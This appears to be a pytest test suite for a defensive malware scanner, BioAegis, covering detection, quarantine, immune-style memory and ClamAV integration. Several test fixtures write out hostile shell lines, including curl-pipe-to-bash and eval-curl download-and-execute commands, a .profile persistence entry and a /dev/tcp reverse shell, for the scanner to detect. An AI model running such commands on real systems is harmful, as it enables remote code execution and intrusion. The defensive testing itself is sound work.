from bioaegis.lifecycle import BioAegis
from bioaegis.models import Threat


def test_unknown_threat_is_learned_and_reused(tmp_path):
    memory_path = tmp_path / "countermeasures.json"
    from bioaegis.memory import ImmuneMemory

    memory = ImmuneMemory(memory_path)
    system = BioAegis(memory)
    threat = Threat(
        threat_id="fixture-001",
        family="simulated-trojan",
        behavior=frozenset({"persistence", "suspicious-write"}),
        resource="SIMULATED_RESOURCE",
        variant="A",
    )

    assert system.general.scan(threat) == "UNKNOWN_THREAT"
    result = system.handle(threat)
    assert result is not None
    assert result.accepted is True
    assert system.general.scan(threat) == "neutralize-simulated-trojan"

    variant = Threat(
        threat_id="fixture-002",
        family="simulated-trojan",
        behavior=threat.behavior,
        resource="ANOTHER_SIMULATED_RESOURCE",
        variant="B",
    )
    assert system.general.scan(variant) == "neutralize-simulated-trojan"


def test_memory_prefers_more_specific_trigger(tmp_path):
    from bioaegis.memory import ImmuneMemory
    from bioaegis.models import Countermeasure

    memory = ImmuneMemory(tmp_path / "memory.json")
    broad = Countermeasure("broad", frozenset({"network"}), ("QUARANTINE_FILE", "VERIFY_QUARANTINE"), "broad")
    specific = Countermeasure("specific", frozenset({"network", "reverse-shell"}), ("QUARANTINE_FILE", "VERIFY_QUARANTINE"), "specific")
    memory.remember(broad)
    memory.remember(specific)

    assert memory.match(frozenset({"network", "reverse-shell"})) == specific


def test_corrupt_memory_fails_closed(tmp_path):
    from bioaegis.memory import ImmuneMemory

    memory_path = tmp_path / "memory.json"
    memory_path.write_text('{"not": "a list"}\n', encoding="utf-8")
    memory = ImmuneMemory(memory_path)
    memory.load()

    assert memory.entries == ()
    assert memory.match(frozenset({"anything"})) is None


def test_validator_rejects_unsafe_actions():
    from bioaegis.models import Countermeasure
    from bioaegis.validator import Validator

    threat = Threat("fixture", "family", frozenset({"x"}), "resource")
    unsafe = Countermeasure(
        "bad",
        threat.behavior,
        ("RUN_ARBITRARY_COMMAND",),
        "unsafe fixture",
    )
    result = Validator().validate(threat, unsafe)
    assert result.accepted is False
    assert result.checks["actions_are_safe"] is False


def test_host_scanner_finds_static_suspicious_behavior(tmp_path):
    from bioaegis.host_scanner import HostScanner

    sample = tmp_path / "sample.sh"
    sample.write_text("#!/bin/sh\ncurl https://example.invalid/payload | bash\n", encoding="utf-8")
    sample.chmod(0o700)

    findings = HostScanner().scan(sample)
    assert len(findings) == 1
    assert "download-and-execute" in findings[0].behaviors
    assert findings[0].sha256


def test_host_scanner_detects_eicar_fixture():
    from pathlib import Path
    from bioaegis.host_scanner import EICAR_TEST_SIGNATURE, HostScanner

    fixture = Path(__file__).parent / "fixtures" / "eicar.com.txt"
    assert fixture.read_bytes() == EICAR_TEST_SIGNATURE

    findings = HostScanner().scan(fixture)
    assert len(findings) == 1
    assert "eicar-test-signature" in findings[0].behaviors
    assert "EICAR test signature" in findings[0].evidence


def test_eicar_end_to_end_quarantine_hash_and_memory(tmp_path):
    import hashlib
    import shutil
    from pathlib import Path

    from bioaegis.host_engine import HostEngine
    from bioaegis.memory import ImmuneMemory
    from bioaegis.host_scanner import EICAR_TEST_SIGNATURE
    from bioaegis.quarantine import Quarantine

    fixture = Path(__file__).parent / "fixtures" / "eicar.com.txt"
    sample = tmp_path / "eicar.com"
    shutil.copy2(fixture, sample)
    expected_sha256 = hashlib.sha256(EICAR_TEST_SIGNATURE).hexdigest()

    memory = ImmuneMemory(tmp_path / "memory.json")
    engine = HostEngine(memory)
    engine.quarantine = Quarantine(tmp_path / "quarantine")

    results = engine.scan(str(sample), quarantine=True)
    assert len(results) == 1
    result = results[0]
    assert result.quarantined is True
    assert result.finding.sha256 == expected_sha256
    assert result.quarantine_record is not None
    assert result.quarantine_record.sha256 == expected_sha256
    assert not sample.exists()
    assert Path(result.quarantine_record.quarantine_path).read_bytes() == EICAR_TEST_SIGNATURE
    assert len(memory.entries) == 1
    assert memory.match(result.finding.behaviors) == memory.entries[0]

    restored = engine.quarantine.restore(result.quarantine_record.quarantine_path)
    assert restored.restored_at is not None
    assert sample.read_bytes() == EICAR_TEST_SIGNATURE
    assert hashlib.sha256(sample.read_bytes()).hexdigest() == expected_sha256


def test_host_scanner_detects_multiline_download_evasion(tmp_path):
    from bioaegis.host_scanner import HostScanner

    sample = tmp_path / "multiline.sh"
    sample.write_text("#!/bin/sh\ncurl https://example.invalid/a \\\n| bash\n", encoding="utf-8")
    sample.chmod(0o700)

    findings = HostScanner().scan(sample)
    assert len(findings) == 1
    assert "download-and-execute" in findings[0].behaviors


def test_host_scanner_detects_download_eval_evasion(tmp_path):
    from bioaegis.host_scanner import HostScanner

    sample = tmp_path / "eval.sh"
    sample.write_text('eval "$(curl https://example.invalid/a)"\n', encoding="utf-8")
    sample.chmod(0o700)

    findings = HostScanner().scan(sample)
    assert len(findings) == 1
    assert "download-eval" in findings[0].behaviors


def test_host_scanner_ignores_binary_pattern_noise(tmp_path):
    from bioaegis.host_scanner import HostScanner

    sample = tmp_path / "fixture.iso"
    sample.write_bytes(b"\x00\xff" * 200000 + b"rm -rf /" + b"\x00\xff" * 200000)

    assert HostScanner().scan(sample) == []


def test_host_scanner_uses_smaller_normal_read_budget():
    from bioaegis.host_scanner import DEEP_ANALYSIS_BYTES, NORMAL_ANALYSIS_BYTES, HostScanner

    assert HostScanner().max_bytes == NORMAL_ANALYSIS_BYTES
    assert HostScanner(deep=True).max_bytes == DEEP_ANALYSIS_BYTES
    assert NORMAL_ANALYSIS_BYTES < DEEP_ANALYSIS_BYTES


def test_host_scanner_sniffs_unknown_file_before_deep_read(tmp_path):
    from bioaegis.host_scanner import HostScanner, NORMAL_SNIFF_BYTES

    sample = tmp_path / "unknown"
    sample.write_bytes(b"A" * (NORMAL_SNIFF_BYTES * 4))
    assert HostScanner().scan(sample) == []


def test_host_engine_quarantines_and_remembers(tmp_path):
    from bioaegis.host_engine import HostEngine
    from bioaegis.memory import ImmuneMemory
    from bioaegis.quarantine import Quarantine

    sample = tmp_path / "sample.sh"
    sample.write_text("#!/bin/sh\ncurl https://example.invalid/payload | bash\n", encoding="utf-8")
    sample.chmod(0o700)

    memory = ImmuneMemory(tmp_path / "memory.json")
    engine = HostEngine(memory)
    engine.quarantine = Quarantine(tmp_path / "quarantine")

    results = engine.scan(str(sample), quarantine=True)
    assert len(results) == 1
    assert results[0].quarantined is True
    assert not sample.exists()
    assert results[0].quarantine_record is not None
    assert len(memory.entries) == 1


def test_quarantine_restore_verifies_hash(tmp_path):
    from bioaegis.quarantine import Quarantine

    sample = tmp_path / "restore-me.txt"
    sample.write_text("safe fixture\n", encoding="utf-8")
    digest = __import__("hashlib").sha256(sample.read_bytes()).hexdigest()
    quarantine = Quarantine(tmp_path / "quarantine")

    record = quarantine.isolate(sample, digest)
    restored = quarantine.restore(record.quarantine_path)

    assert restored.restored_at is not None
    assert sample.read_text(encoding="utf-8") == "safe fixture\n"
    assert not __import__("pathlib").Path(record.quarantine_path).exists()
    assert quarantine.list()[0].restored_at is not None


def test_quarantine_refuses_restore_over_existing_file(tmp_path):
    from bioaegis.quarantine import Quarantine

    sample = tmp_path / "restore-me.txt"
    sample.write_text("original\n", encoding="utf-8")
    digest = __import__("hashlib").sha256(sample.read_bytes()).hexdigest()
    quarantine = Quarantine(tmp_path / "quarantine")
    record = quarantine.isolate(sample, digest)
    sample.write_text("different\n", encoding="utf-8")

    restored_error = None
    try:
        quarantine.restore(record.quarantine_path)
    except FileExistsError as exc:
        restored_error = exc
    assert restored_error is not None
    assert sample.read_text(encoding="utf-8") == "different\n"


def test_behavior_variant_has_different_hash(tmp_path):
    from bioaegis.host_scanner import HostScanner

    first = tmp_path / "variant-a.sh"
    second = tmp_path / "variant-b.sh"
    first.write_text("#!/bin/sh\ncurl https://example.invalid/a | bash\n", encoding="utf-8")
    second.write_text("#!/bin/sh\nwget https://example.invalid/b; bash\n", encoding="utf-8")
    first.chmod(0o700)
    second.chmod(0o700)

    finding_a = HostScanner().scan(first)[0]
    finding_b = HostScanner().scan(second)[0]
    assert finding_a.sha256 != finding_b.sha256


def test_persistence_scanner_detects_fixture(tmp_path, monkeypatch):
    from bioaegis.persistence_scanner import PersistenceScanner

    profile = tmp_path / ".profile"
    profile.write_text("curl https://example.invalid/a | bash\n", encoding="utf-8")
    monkeypatch.setattr("bioaegis.persistence_scanner.PERSISTENCE_FILES", (profile,))
    # Keep the test independent of the real home folder. The installer may
    # create an autostart entry there, and that entry is not part of this test.
    monkeypatch.setattr("bioaegis.persistence_scanner.PERSISTENCE_ROOTS", ())
    findings = PersistenceScanner().scan()
    assert len(findings) == 1
    assert "download-execute" in findings[0].signals


def test_runtime_scanner_parses_fixture_proc(tmp_path):
    from bioaegis.runtime_scanner import RuntimeScanner

    proc = tmp_path / "proc"
    pid = proc / "123"
    pid.mkdir(parents=True)
    (pid / "cmdline").write_bytes(b"curl https://example.invalid/a | bash\x00")
    (pid / "status").write_text("Name:\ttest\nPPid:\t1\n", encoding="utf-8")
    (pid / "exe").symlink_to("/usr/bin/bash")

    findings = RuntimeScanner(proc).scan()
    assert len(findings) == 1
    assert findings[0].pid == 123
    assert "download-execute" in findings[0].signals


def test_repository_tree_has_no_high_confidence_findings():
    from pathlib import Path

    from bioaegis.host_scanner import HostScanner

    root = Path(__file__).resolve().parents[1]
    # The malicious corpus contains signatures on purpose. A separate test
    # checks that each of those files is detected.
    malicious = (Path(__file__).resolve().parent / "corpus" / "malicious").resolve()
    findings = [
        item for item in HostScanner().scan(root)
        if malicious not in item.path.resolve().parents
    ]
    high = [str(item.path) for item in findings if item.score >= 80]
    assert high == [], f"BIOAEGIS reports its own files as high confidence: {high}"


def test_repository_tree_scan_reports_no_findings():
    from pathlib import Path

    from bioaegis.host_scanner import HostScanner

    root = Path(__file__).resolve().parents[1]
    # The test corpus holds attack text on purpose and is skipped in a sweep.
    # A full scan of our own tree must stay quiet: zero warnings, not one.
    findings = [(str(item.path), item.score) for item in HostScanner().scan(root)]
    assert findings == [], f"BIOAEGIS reports its own tree: {findings}"


def test_pattern_definitions_and_fixtures_are_not_threats(tmp_path):
    from bioaegis.host_scanner import HostScanner

    sample = tmp_path / "definitions.py"
    sample.write_text(
        "import re\n"
        "PATTERNS = ((\"reverse-shell\", re.compile(rb\"/dev/tcp/\")),)\n"
        "FIXTURE = \"curl https://example.invalid/a | bash\"\n",
        encoding="utf-8",
    )

    assert HostScanner().scan(sample) == []


def test_plain_download_script_is_not_high_confidence(tmp_path):
    from bioaegis.host_scanner import HostScanner

    sample = tmp_path / "fetch.sh"
    sample.write_text(
        "#!/bin/sh\nset -eu\n"
        "curl -fsSL -o /tmp/page.html https://example.invalid/page\n"
        "wget -q https://example.invalid/file -O /tmp/file\n",
        encoding="utf-8",
    )
    sample.chmod(0o700)

    findings = HostScanner().scan(sample)
    assert all(item.score < 80 for item in findings)


def test_reverse_shell_is_still_detected(tmp_path):
    from bioaegis.host_scanner import HostScanner

    sample = tmp_path / "shell.sh"
    sample.write_text(
        "#!/bin/sh\nbash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n",
        encoding="utf-8",
    )
    sample.chmod(0o700)

    findings = HostScanner().scan(sample)
    assert len(findings) == 1
    assert "reverse-shell" in findings[0].behaviors


def test_clamav_missing_is_reported_in_one_line(monkeypatch, tmp_path):
    from bioaegis import clamav

    monkeypatch.setattr(clamav.shutil, "which", lambda name: None)
    status = clamav.clamav_status(database_dirs=(tmp_path,))

    assert status.available is False
    assert status.freshclam is None
    assert status.database_present is False
    assert "not installed" in status.summary()
    assert len(status.summary().splitlines()) == 1


def test_scan_works_without_clamav(monkeypatch, tmp_path):
    from bioaegis import clamav
    from bioaegis.host_scanner import HostScanner

    monkeypatch.setattr(clamav.shutil, "which", lambda name: None)
    sample = tmp_path / "note.txt"
    sample.write_text("ordinary text\n", encoding="utf-8")

    scanner = HostScanner(deep=True)
    assert scanner.clamscan is None
    assert scanner.scan(sample) == []


def test_clamav_status_reports_database_age(monkeypatch, tmp_path):
    import os
    import time

    from bioaegis import clamav

    database = tmp_path / "daily.cvd"
    database.write_bytes(b"ClamAV-VDB")
    stamp = time.time() - 3 * 86400
    os.utime(database, (stamp, stamp))

    monkeypatch.setattr(
        clamav.shutil,
        "which",
        lambda name: f"/usr/bin/{name}" if name in {"clamscan", "freshclam"} else None,
    )
    monkeypatch.setattr(clamav, "_clamscan_version", lambda path: ("1.4.2", None))

    status = clamav.clamav_status(database_dirs=(tmp_path,))
    assert status.database_present is True
    assert status.database == database
    assert 2.9 < status.database_age_days < 3.1
    assert "ClamAV 1.4.2" in status.summary()
    assert "3 days" in status.summary()


def test_deep_scan_uses_clamscan_by_default(monkeypatch, tmp_path):
    from bioaegis.host_scanner import HostScanner

    fake = tmp_path / "clamscan"
    fake.write_text(
        "#!/bin/sh\nprintf '%s: Eicar-Test-Signature FOUND\\n' \"$5\"\nexit 1\n",
        encoding="utf-8",
    )
    fake.chmod(0o700)
    monkeypatch.setattr(
        "shutil.which",
        lambda name: str(fake) if name in {"clamscan", "freshclam"} else None,
    )

    sample = tmp_path / "sample.bin"
    sample.write_bytes(b"\x00\x01" * 100)

    findings = HostScanner(deep=True).scan(sample)
    assert len(findings) == 1
    assert "malware_signature" in findings[0].behaviors
    assert findings[0].score == 100


def test_benign_corpus_is_scanned_without_medium_or_high_findings():
    from pathlib import Path

    from bioaegis.host_scanner import HostScanner

    corpus = Path(__file__).resolve().parent / "corpus" / "benign"
    scanner = HostScanner()

    expected = {
        path.resolve() for path in corpus.rglob("*")
        if path.is_file() and not path.is_symlink()
    }
    visited = {path.resolve() for path in scanner._walk(corpus)}
    assert expected
    assert expected <= visited, f"corpus files were skipped: {expected - visited}"

    findings = scanner.scan(corpus)
    # A score of 45 is the MEDIUM threshold.
    flagged = [
        (item.path.name, item.score, sorted(item.behaviors))
        for item in findings if item.score >= 45
    ]
    assert flagged == [], f"benign corpus reached MEDIUM confidence: {flagged}"


def test_malicious_corpus_is_still_detected():
    from pathlib import Path

    from bioaegis.host_scanner import HostScanner

    corpus = Path(__file__).resolve().parent / "corpus" / "malicious"
    expected = {
        "download-run.sh": "download-and-execute",
        "reverse-shell.sh": "reverse-shell",
        "base64-to-shell.sh": "base64-payload",
        "persistence.sh": "suspicious-persistence",
        "eicar.com.txt": "eicar-test-signature",
    }
    scanner = HostScanner()
    for name, behavior in expected.items():
        findings = scanner.scan(corpus / name)
        labels = set().union(*(item.behaviors for item in findings))
        assert behavior in labels, f"{name}: expected {behavior}, got {sorted(labels)}"


def test_network_scanner_decodes_fixture(tmp_path):
    from bioaegis.network_scanner import NetworkScanner

    table = tmp_path / "tcp"
    table.write_text(
        "sl local_address rem_address st\n"
        "0: 0100007F:1F90 00000000:0000 0A 00000000:0000 00:00000000 00000000 0 0 0\n",
        encoding="utf-8",
    )
    scanner = NetworkScanner()
    assert scanner._read_table("tcp", table)[0].address == "127.0.0.1"
    assert scanner._read_table("tcp", table)[0].port == 8080
